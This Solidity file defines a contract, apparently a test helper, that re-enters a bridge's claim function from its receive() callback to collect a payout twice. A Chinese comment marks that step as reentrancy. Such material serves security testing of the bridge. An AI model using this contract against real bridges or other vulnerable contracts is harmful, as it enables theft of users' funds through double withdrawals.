// SPDX-License-Identifier: MIT
pragma solidity 0.8.19;

interface IBridgeClaim {
    function claim(
        uint64 batchId,
        uint64 nonce,
        bytes32 sender32,
        address recipient,
        uint256 amount,
        bytes32[10] calldata merkleProof,
        uint256 leafIndex
    ) external;
}

contract ReentrantReceiver {
    IBridgeClaim public bridge;
    bool public attacked;

    // attack params
    uint64 public batchId;
    uint64 public nonce;
    bytes32 public sender32;
    uint256 public amount;
    bytes32[10] public proof;
    uint256 public leafIndex;

    constructor(address _bridge) {
        bridge = IBridgeClaim(_bridge);
    }

    function arm(
        uint64 _batchId,
        uint64 _nonce,
        bytes32 _sender32,
        uint256 _amount,
        bytes32[10] calldata _proof,
        uint256 _leafIndex
    ) external {
        batchId = _batchId;
        nonce = _nonce;
        sender32 = _sender32;
        amount = _amount;
        proof = _proof;
        leafIndex = _leafIndex;
        attacked = false;
    }

    receive() external payable {
        // 重入：在第一次 payout 的回调中再次 claim
        if (!attacked) {
            attacked = true;
            bridge.claim(batchId, nonce, sender32, address(this), amount, proof, leafIndex);
        }
    }
}
